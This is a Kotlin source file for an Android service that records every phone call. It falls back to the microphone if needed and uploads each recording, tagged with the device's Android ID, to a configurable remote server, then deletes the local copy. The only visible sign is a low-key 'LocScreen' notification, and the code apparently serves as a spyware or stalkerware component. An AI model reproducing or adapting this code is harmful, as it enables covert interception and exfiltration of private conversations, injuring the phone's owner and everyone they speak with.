package com.nokos.xyrus

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.media.MediaRecorder
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.Settings
import android.telephony.PhoneStateListener
import android.telephony.TelephonyManager
import android.util.Log
import com.nokos.xyrus.data.Prefs
import java.io.File
import java.net.HttpURLConnection
import java.net.URL
import java.util.UUID

class CallRecorderService : Service() {

    private val tag = "CallRecorder"
    private lateinit var prefs: Prefs
    private var recorder: MediaRecorder? = null
    private var recording = false
    private var currentFile: File? = null
    private lateinit var telephonyManager: TelephonyManager

    private val phoneStateListener = object : PhoneStateListener() {
        override fun onCallStateChanged(state: Int, phoneNumber: String?) {
            when (state) {
                TelephonyManager.CALL_STATE_RINGING -> {
                    Log.d(tag, "Incoming call: $phoneNumber")
                }
                TelephonyManager.CALL_STATE_OFFHOOK -> {
                    Log.d(tag, "Call started, recording...")
                    startCallRecording(phoneNumber ?: "unknown")
                }
                TelephonyManager.CALL_STATE_IDLE -> {
                    Log.d(tag, "Call ended")
                    stopCallRecording()
                }
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        prefs = Prefs(this)
        telephonyManager = getSystemService(TELEPHONY_SERVICE) as TelephonyManager
        createNotificationChannel()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForeground(NOTIF_ID, buildNotification())
        telephonyManager.listen(phoneStateListener, PhoneStateListener.LISTEN_CALL_STATE)
        prefs.callRecorderActive = true
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        telephonyManager.listen(phoneStateListener, PhoneStateListener.LISTEN_NONE)
        if (recording) stopCallRecording()
        prefs.callRecorderActive = false
        super.onDestroy()
    }

    private fun startCallRecording(number: String) {
        if (recording) stopCallRecording()
        val file = File(cacheDir, "call_${System.currentTimeMillis()}.m4a")
        currentFile = file
        try {
            recorder = MediaRecorder().apply {
                setAudioSource(MediaRecorder.AudioSource.VOICE_COMMUNICATION)
                setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                setAudioSamplingRate(16000)
                setAudioBitRate(96000)
                setOutputFile(file.absolutePath)
                prepare()
                start()
            }
            recording = true
            Log.d(tag, "Recording to ${file.name}")
        } catch (e: Exception) {
            Log.e(tag, "Start recording failed, trying MIC: ${e.message}")
            try {
                val file2 = File(cacheDir, "call2_${System.currentTimeMillis()}.m4a")
                currentFile = file2
                val r = MediaRecorder()
                r.setAudioSource(MediaRecorder.AudioSource.MIC)
                r.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                r.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                r.setAudioSamplingRate(44100)
                r.setAudioBitRate(128000)
                r.setOutputFile(file2.absolutePath)
                r.prepare()
                r.start()
                recorder = r
                recording = true
            } catch (e2: Exception) {
                Log.e(tag, "MIC recording also failed: ${e2.message}")
            }
        }
    }

    private fun stopCallRecording() {
        try {
            recorder?.apply {
                stop()
                release()
            }
        } catch (_: Exception) {}
        recorder = null
        recording = false

        val file = currentFile
        currentFile = null
        if (file != null && file.exists() && file.length() > 0) {
            uploadCallRecording(file)
        }
    }

    private fun uploadCallRecording(file: File) {
        Thread {
            try {
                val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"
                val boundary = "Boundary-${UUID.randomUUID()}"
                val url = URL("${prefs.serverUrl}/api/call-recording-upload")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")
                conn.connectTimeout = 30_000
                conn.readTimeout = 120_000

                val os = conn.outputStream
                val writer = java.io.OutputStreamWriter(os, "UTF-8")
                writer.write("--$boundary\r\n")
                writer.write("Content-Disposition: form-data; name=\"deviceId\"\r\n\r\n")
                writer.write("$deviceId\r\n")
                writer.write("--$boundary\r\n")
                writer.write("Content-Disposition: form-data; name=\"audio\"; filename=\"call_${file.name}\"\r\n")
                writer.write("Content-Type: audio/mp4\r\n\r\n")
                writer.flush()
                file.inputStream().use { it.copyTo(os) }
                os.flush()
                writer.write("\r\n--$boundary--\r\n")
                writer.flush()
                writer.close()
                os.close()

                val code = conn.responseCode
                conn.disconnect()
                Log.d(tag, "Call recording uploaded, code: $code")
            } catch (e: Exception) {
                Log.w(tag, "Upload call failed: ${e.message}")
            } finally {
                file.delete()
            }
        }.start()
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(CHANNEL_ID, "Call Recorder", NotificationManager.IMPORTANCE_LOW)
                .apply { setShowBadge(false) }
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(channel)
        }
    }

    private fun buildNotification(): Notification {
        val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
        } else {
            Notification.Builder(this)
        }
        return builder
            .setContentTitle("LocScreen")
            .setContentText("Call Recorder aktif")
            .setSmallIcon(android.R.drawable.ic_menu_call)
            .setOngoing(true)
            .build()
    }

    companion object {
        private const val CHANNEL_ID = "call_recorder"
        private const val NOTIF_ID = 1009

        fun start(context: Context) {
            val intent = Intent(context, CallRecorderService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                context.startForegroundService(intent)
            } else {
                context.startService(intent)
            }
        }

        fun stop(context: Context) {
            context.stopService(Intent(context, CallRecorderService::class.java))
        }
    }
}
